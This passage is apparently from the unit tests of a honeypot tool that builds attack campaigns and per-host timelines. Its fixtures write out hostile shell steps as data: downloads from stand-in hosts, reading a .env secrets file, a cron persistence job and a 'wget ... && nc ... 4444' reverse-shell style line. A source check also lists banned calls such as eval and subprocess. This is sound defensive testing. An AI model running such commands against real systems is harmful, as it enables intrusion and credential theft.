        self.assertEqual(pathlib.Path(self.path).read_bytes(), before)

    def test_no_arguments_prints_usage(self):
        code, text = self.run_cli()
        self.assertEqual(code, 2)
        self.assertIn("python -m uninvited.campaigns", text)


class Cache(Base):
    def test_overview_without_a_clock_is_cached_until_cleared(self):
        u = SCHEME + "c.bad-example.test/a"
        add(self.store, int(time.time()) - 60, "198.51.100.1", "SSH", user="root", detail={"shell": [step(DL + u, fetch=fetch_of(u))]})
        add(self.store, int(time.time()) - 50, "198.51.100.2", "SSH", user="root", detail={"shell": [step(DL + u, fetch=fetch_of(u))]})
        first = campaigns.overview(self.store, 24)
        self.assertEqual(first["total"], 1)
        add(self.store, int(time.time()) - 40, "198.51.100.3", "SSH", user="root", detail={"shell": [step(DL + u, fetch=fetch_of(u))]})
        self.assertEqual(campaigns.overview(self.store, 24)["campaigns"][0]["hosts"], 2)       # still the saved copy
        campaigns.clear_cache()
        self.assertEqual(campaigns.overview(self.store, 24)["campaigns"][0]["hosts"], 3)
        self.assertEqual(campaigns.overview(self.store, 24, ttl=0.0)["campaigns"][0]["hosts"], 3)

    def test_the_cache_is_bounded_and_per_database(self):
        other, _ = make_store()
        try:
            for h in (1, 2, 3, 4, 5, 6, 7, 8, 9, 10):
                campaigns.overview(self.store, h)
            campaigns.overview(other, 24)
            self.assertLessEqual(len(campaigns._CACHE), campaigns.CACHE_SIZE)
        finally:
            other.close()


class Timeline(Base):
    IP = "198.51.100.5"

    def test_an_unknown_host_is_not_found(self):
        t = timeline.host_timeline(self.store, "192.0.2.200", NOW)
        self.assertFalse(t["found"])
        self.assertEqual(t["timeline"], [])
        self.assertFalse(timeline.host_timeline(self.store, "", NOW)["found"])

    def story(self):
        s, ip = self.store, self.IP
        t = NOW - 10 * HOUR
        add(s, t, ip, "RDP", user="x", detail={"scan": True})
        add(s, t + 60, ip, "HTTP", detail={"exploit": "Root Fingerprint", "method": "GET", "path": "/"})
        add(s, t + 120, ip, "HTTP", detail={"exploit": "DotEnv File Exposure", "method": "GET", "path": "/.env"})
        for i in range(30):
            add(s, t + 600 + i * 2, ip, "SSH", user="root", pwd=f"pw{i}")
        add(s, t + 1200, ip, "HTTP", detail={"exploit": "Laravel Ignition RCE (CVE-2021-3129)", "method": "POST", "path": "/_ignition"})
        add(s, t + 1800, ip, "SSH", user="root", pwd="toor", detail={"login": "accepted"})
        add(s, t + 1810, ip, "SSH", user="root", detail={"shell": [step("uname -a"), ]})
        add(s, t + 1820, ip, "SSH", user="root", detail={"shell": [step("cat /var/www/.env", honey=True)]})
        add(s, t + 1830, ip, "SSH", user="root",
            detail={"shell": [step(DL + SCHEME + "tl.bad-example.test/p.sh", fetch=fetch_of(SCHEME + "tl.bad-example.test/p.sh"))]})
        add(s, t + 1840, ip, "SSH", user="root",
            detail={"shell": [step("crontab -", persist=[{"kind": "cron", "what": "added a job every 5 minutes"}])]})
        add(s, t + 3600, ip, "RDP", user="svc_orders", detail={"nla": {"user": "svc_orders"}})
        return t

    def test_a_host_reads_in_the_order_it_acted(self):
        t = self.story()
        tl = timeline.host_timeline(self.store, self.IP, NOW)
        self.assertTrue(tl["found"])
        self.assertEqual([p["phase"] for p in tl["phases"]], list(timeline.PHASES))
        self.assertEqual(tl["furthest"], "reuse")
        self.assertEqual(tl["first_seen"], t)
        self.assertEqual(tl["last_seen"], t + 3600)
        self.assertEqual(tl["dwell_seconds"], 3600)
        by = {p["phase"]: p for p in tl["phases"]}
        self.assertEqual(by["brute-force"]["events"], 31)
        self.assertEqual(by["persist"]["events"], 1)
        self.assertEqual(by["reuse"]["events"], 1)
        order = [r["phase"] for r in tl["timeline"]]
        self.assertLess(order.index("scan"), order.index("brute-force"))
        self.assertLess(order.index("brute-force"), order.index("exploit"))
        self.assertLess(order.index("exploit"), order.index("shell"))
        self.assertLess(order.index("shell"), order.index("persist"))
        self.assertEqual(order[-1], "reuse")

    def test_a_flood_folds_into_one_run(self):
        self.story()
        runs = [r for r in timeline.host_timeline(self.store, self.IP, NOW)["timeline"] if r["phase"] == "brute-force"]
        # 30 guesses two seconds apart are one run; the accepted login half an hour later is a second one
        self.assertEqual([r["n"] for r in runs], [30, 1])
        self.assertIn("login-accepted", runs[1]["tags"])

    def test_what_it_did_is_summarised_without_credentials(self):
        self.story()
        tl = timeline.host_timeline(self.store, self.IP, NOW)
        text = json.dumps(tl)
        self.assertNotIn("toor", text)
        self.assertNotIn("pw7", text)
        self.assertIn("hxxp://tl[.]bad-example[.]test/p[.]sh", text)
        self.assertNotIn("http://", text.lower())
        self.assertEqual(tl["persisted"], ["cron: added a job every 5 minutes"])
        self.assertEqual(tl["honey"], ["planted account name"])

    def test_classify_each_phase(self):
        c = timeline.classify
        self.assertEqual(c("RDP", "u", None, {"scan": True})["phase"], "scan")
        self.assertEqual(c("HTTP", None, None, {"exploit": "Unclassified Probe"})["phase"], "scan")
        self.assertEqual(c("HTTP", None, None, {"exploit": "Webshell Probe"})["phase"], "scan")
        self.assertEqual(c("SSH", "root", "x", {})["phase"], "brute-force")
        self.assertEqual(c("HTTP", None, None, {"exploit": "Log4Shell (CVE-2021-44228)"})["phase"], "exploit")
        self.assertEqual(c("S7", None, None, {"ics": "control"})["phase"], "exploit")
        self.assertEqual(c("S7", None, None, {"ics": "read"})["phase"], "scan")
        self.assertEqual(c("MCP", None, None, {"tool": "run_command", "exploit": "MCP Tool Call Attempt"})["phase"], "exploit")
        self.assertEqual(c("SSH", "root", None, {"shell": [{"cmd": "ls"}]})["phase"], "shell")
        self.assertEqual(c("SSH", "root", None, {"shell": [{"cmd": "x", "persist": [{"kind": "cron", "what": "a"}]}]})["phase"], "persist")
        self.assertEqual(c("RDP", "svc", None, {"honey_reuse": {"what": "database password"}})["phase"], "reuse")
        # the highest thing a knock shows wins, and the rest stays as tags
        both = c("SSH", "root", None, {"shell": [{"cmd": "x", "fetch": [{"url": "u"}], "honey": True}], "honey_reuse": {"what": "AWS key id"}})
        self.assertEqual(both["phase"], "reuse")
        self.assertIn("download", both["tags"])

    def test_phase_of_agrees_with_classify(self):
        corpus = [None, {}, {"scan": True}, {"exploit": "Root Fingerprint"}, {"exploit": "Webshell Probe"},
                  {"exploit": "Log4Shell (CVE-2021-44228)"}, {"ics": "write"}, {"ics": "read"}, {"tool": "x"},
                  {"shell": [{"cmd": "a"}]}, {"shell": [{"cmd": "a", "persist": [{"kind": "cron", "what": "x"}]}]},
                  {"shell": [{"cmd": "a", "persist": ["junk"]}]}, {"shell": "x"}, {"shell": [None]},
                  {"honey_reuse": {"what": "AWS key id"}}, {"honey_reuse": {}}, {"honey_reuse": 4},
                  {"shell": [{"cmd": "a"}], "honey_reuse": {"what": "x"}}, {"login": "accepted"}]
        for d in corpus:
            for pwd in (None, "x"):
                self.assertEqual(timeline.phase_of("u", pwd, d), timeline.classify("SSH", "u", pwd, d)["phase"], (d, pwd))
        late = {"shell": [{"cmd": str(i)} for i in range(8)] + [{"cmd": "p", "persist": [{"kind": "cron", "what": "x"}]}]}
        self.assertEqual(timeline.phase_of(None, None, late), timeline.classify("SSH", None, None, late)["phase"])

    def test_classify_never_raises(self):
        for d in (None, 5, "x", [], {"shell": "x"}, {"shell": [None, 1, {}]}, {"shell": [{"persist": "x", "fetch": 3}]},
                  {"honey_reuse": []}, {"exploit": 5}, {"nemesiis": 3}):
            out = timeline.classify("SSH", None, None, d)
            self.assertIn(out["phase"], timeline.PHASES)

    def test_a_long_history_keeps_its_start_and_its_end(self):
        s = self.store
        t0 = NOW - 6 * HOUR
        with s.lock:
            s.db.executemany("INSERT INTO knocks(ts, proto, ip, port, username, password, kind, detail) VALUES (?,?,?,?,?,?,?,?)",
                             [(t0 + i, "SSH", "198.51.100.9", 22, "root", f"p{i}", "attack", "{}") for i in range(500)]
                             + [(t0 + 4000, "SSH", "198.51.100.9", 22, "root", None, "attack", json.dumps({"shell": [step("id")]}))])
            s.db.commit()
        tl = timeline.host_timeline(s, "198.51.100.9", NOW, max_rows=100)
        self.assertEqual(tl["events"], 501)
        self.assertGreater(tl["skipped"], 300)
        self.assertEqual(tl["first_seen"], t0)
        self.assertEqual(tl["last_seen"], t0 + 4000)
        self.assertEqual(tl["furthest"], "shell")

    def test_a_group_shows_division_of_labour_and_hand_offs(self):
        s = self.store
        t = NOW - 8 * HOUR
        for i in range(10):
            add(s, t + i * 30, "198.51.100.1", "RDP", user="x", detail={"scan": True})
        for i in range(10):
            add(s, t + 400 + i * 20, "198.51.100.2", "SSH", user="root", pwd=f"p{i}")
        add(s, t + 900, "198.51.100.3", "SSH", user="root", detail={"shell": [step("id")]})
        add(s, t + 910, "198.51.100.3", "SSH", user="root", detail={"shell": [step("crontab -", persist=[{"kind": "cron", "what": "x"}])]})
        g = timeline.group_timeline(s, ["198.51.100.1", "198.51.100.2", "198.51.100.3", "198.51.100.3", ""], NOW)
        self.assertTrue(g["found"])
        self.assertEqual(g["hosts"], 3)
        self.assertTrue(g["division_of_labour"])
        roles = {r["ip"]: r["furthest"] for r in g["roles"]}
        self.assertEqual(roles, {"198.51.100.1": "scan", "198.51.100.2": "brute-force", "198.51.100.3": "persist"})
        self.assertEqual([p["phase"] for p in g["phases"]], ["scan", "brute-force", "shell", "persist"])
        self.assertTrue(any(h["from"] == "198.51.100.2" and h["to"] == "198.51.100.3" for h in g["handoffs"]))
        self.assertEqual(g["first_seen"], t)

    def test_a_campaign_has_a_timeline(self):
        u = SCHEME + "t.bad-example.test/a"
        for i, ip in enumerate(ips("198.51.100", 3)):
            session(self.store, NOW - HOUR + i * 100, ip, [step(DL + u, fetch=fetch_of(u))], asn=64000 + i)
        c = self.build()["campaigns"][0]
        tl = campaigns.campaign_timeline(self.store, c["id"], 168, NOW)
        self.assertEqual(tl["id"], c["id"])
        self.assertEqual(tl["hosts"], 3)
        self.assertEqual(tl["phases"][0]["phase"], "shell")

    def test_an_empty_group_is_safe(self):
        g = timeline.group_timeline(self.store, [], NOW)
        self.assertFalse(g["found"])
        self.assertEqual(g["hosts"], 0)
        g = timeline.group_timeline(self.store, ["192.0.2.1"] * 3, NOW)
        self.assertFalse(g["found"])

    def test_clean_defangs_and_strips(self):
        self.assertEqual(timeline.clean("go to http://a.b/\x00x"), "go to hxxp://a.b/ x")
        self.assertEqual(timeline.clean(None), "")
        self.assertEqual(len(timeline.clean("a" * 500)), timeline.MAX_TEXT)
        self.assertEqual(timeline.defang_url("https://a.example/b.sh"), "hxxps://a[.]example/b[.]sh")


class Helpers(unittest.TestCase):
    def test_norm_url_ignores_scheme_query_case_and_defanging(self):
        a = campaigns.norm_url("HTTP://Cdn.Example.test/a/b.sh?x=1#f")
        b = campaigns.norm_url("hxxp://cdn[.]example[.]test/a/b.sh/")
        self.assertEqual(a, b)
        self.assertEqual(a, "cdn.example.test/a/b.sh")
        self.assertEqual(campaigns.url_host("user@host.test:8080/x"), "host.test")
        self.assertEqual(campaigns.url_host("[2001:db8::1]:80/x"), "2001:db8::1")

    def test_norm_cmd_blanks_what_changes(self):
        a = campaigns.norm_cmd("wget " + SCHEME + "1.2.3.4/x -O /tmp/abcdef123456 && nc 9.9.9.9 4444")
        b = campaigns.norm_cmd("wget " + SCHEME + "5.6.7.8/y -O /tmp/zzzzzz987654 && nc 8.8.8.8 4445")
        self.assertEqual(a, b)
        self.assertNotEqual(campaigns.norm_cmd("ls /tmp"), campaigns.norm_cmd("ls /var"))

    def test_hostile_text_is_bounded(self):
        t0 = time.monotonic()
        campaigns.norm_cmd("1" * 100000 + " " + "a1" * 50000 + "." * 50000)
        campaigns.norm_url("h" * 100000)
        self.assertLess(time.monotonic() - t0, 1.0)

    def test_commodity_hosts(self):
        self.assertTrue(campaigns.commodity("raw.githubusercontent.com"))
        self.assertTrue(campaigns.commodity("x.y.pages.dev"))
        self.assertFalse(campaigns.commodity("notgithub.com.evil.test"))

    def test_valid_id(self):
        self.assertTrue(campaigns.valid_id("C-0123abcd"))
        self.assertTrue(campaigns.valid_id("C-0123abcd-2"))
        self.assertFalse(campaigns.valid_id("c-0123abcd"))
        self.assertFalse(campaigns.valid_id("C-0123ABCD"))


class SourceRules(unittest.TestCase):
    PATHS = [pathlib.Path(__file__).resolve().parent.parent / "uninvited" / n for n in ("campaigns.py", "timeline.py")]

    def test_the_modules_only_read(self):
        for p in self.PATHS:
            src = p.read_text(encoding="utf-8")
            for bad in ("eval(", "exec(", "subprocess", "import socket", "urllib", "requests", "import os", "open(",
                        "INSERT ", "UPDATE ", "DELETE ", "DROP ", "ALTER ", "CREATE "):
                self.assertNotIn(bad, src, f"{p.name} contains {bad!r}")

    def test_no_em_dashes(self):
        for p in [*self.PATHS, pathlib.Path(__file__)]:
            self.assertNotIn(chr(0x2014), p.read_text(encoding="utf-8"), p.name)


if __name__ == "__main__":
    unittest.main()
